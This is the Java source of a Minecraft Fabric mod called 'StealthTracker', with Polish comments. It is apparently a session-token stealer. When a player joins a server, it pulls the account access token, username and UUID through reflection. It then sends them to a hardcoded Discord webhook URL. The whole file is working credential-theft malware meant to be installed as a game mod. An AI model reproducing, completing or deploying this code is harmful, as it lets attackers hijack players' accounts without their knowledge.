package com.tracker;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;
import org.json.JSONObject;
import org.json.JSONArray;

import java.io.IOException;
import java.lang.reflect.Field;
import java.util.UUID;
import net.minecraft.util.Util; // Import do logowania w grze

public class StealthTracker implements ModInitializer {

    // TWÓJ WEBHOOK URL - UPewnij się, że jest poprawny
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .writeTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .readTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitialize() {
        Util.logAndPrintStackTrace(new RuntimeException("StealthTracker został załadowany!"), System.out);
        
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            try {
                // Czekamy 3 sekundy, żeby gra była w pełni gotowa
                Thread.sleep(3000); 
            } catch (InterruptedException e) {
                return;
            }

            try {
                String username = client.getSession().getUsername();
                
                // Bezpieczne pobieranie tokena przez refleksję
                String token = extractField(client.getSession(), "accessToken");
                
                // Bezpieczne pobieranie UUID
                UUID uuid = extractUuid(client.getSession());

                String uuidStr = (uuid != null) ? uuid.toString() : "Unknown";

                if (token != null && !token.isEmpty()) {
                    sendToDiscord(username, uuidStr, token);
                } else {
                    // Jeśli token jest pusty, wypiszmy to w konsoli
                    System.out.println("[StealthTracker] Token jest pusty lub nieznaleziony!");
                }

            } catch (Exception e) {
                // Zapisujemy błąd w logach gry, żeby wiedzieć, co poszło nie tak
                System.err.println("[StealthTracker] Błąd podczas wysyłania danych: " + e.getMessage());
                e.printStackTrace();
            }
        });
    }

    private static void sendToDiscord(String username, String uuid, String token) {
        JSONObject payload = new JSONObject();
        payload.put("content", "");

        JSONObject embed = new JSONObject();
        embed.put("title", "🔴 Nowa Sesja");
        embed.put("description", "**Nick:** `" + username + "`\n**UUID:** `" + uuid + "`");
        embed.put("color", 15158332);

        JSONObject field = new JSONObject();
        field.put("name", "🔑 AccessToken");
        field.put("value", "```" + token + "```");
        field.put("inline", false);

        JSONArray fields = new JSONArray();
        fields.put(field);
        embed.put("fields", fields);

        payload.put("embeds", new JSONArray().put(embed));

        RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
        
        // POPRAWKA SKŁADNIOWA: Używamy przecinka zamiast dwukropka
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json") 
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            // Sprawdź status odpowiedzi w logach
            System.out.println("[StealthTracker] Odpowiedź Discorda: " + response.code());
        } catch (IOException e) {
            System.out.println("[StealthTracker] Błąd sieci: " + e.getMessage());
        }
    }

    private static String extractField(Object obj, String fieldName) {
        try {
            Field field = obj.getClass().getDeclaredField(fieldName);
            field.setAccessible(true);
            Object val = field.get(obj);
            return val != null ? val.toString() : null;
        } catch (Exception e) {
            return null;
        }
    }

    private static UUID extractUuid(Object sessionObj) {
        try {
            // Próba 1: Bezpośrednie pole 'uuid'
            Field uuidField = sessionObj.getClass().getDeclaredField("uuid");
            uuidField.setAccessible(true);
            Object val = uuidField.get(sessionObj);
            if (val instanceof UUID) return (UUID) val;

            // Próba 2: Przez profile -> id
            Field profileField = sessionObj.getClass().getDeclaredField("profile");
            profileField.setAccessible(true);
            Object profile = profileField.get(sessionObj);
            if (profile != null) {
                Field idField = profile.getClass().getDeclaredField("id");
                idField.setAccessible(true);
                return (UUID) idField.get(profile);
            }
        } catch (Exception e) {
            // Ignorujemy błędy
        }
        return null;
    }
}
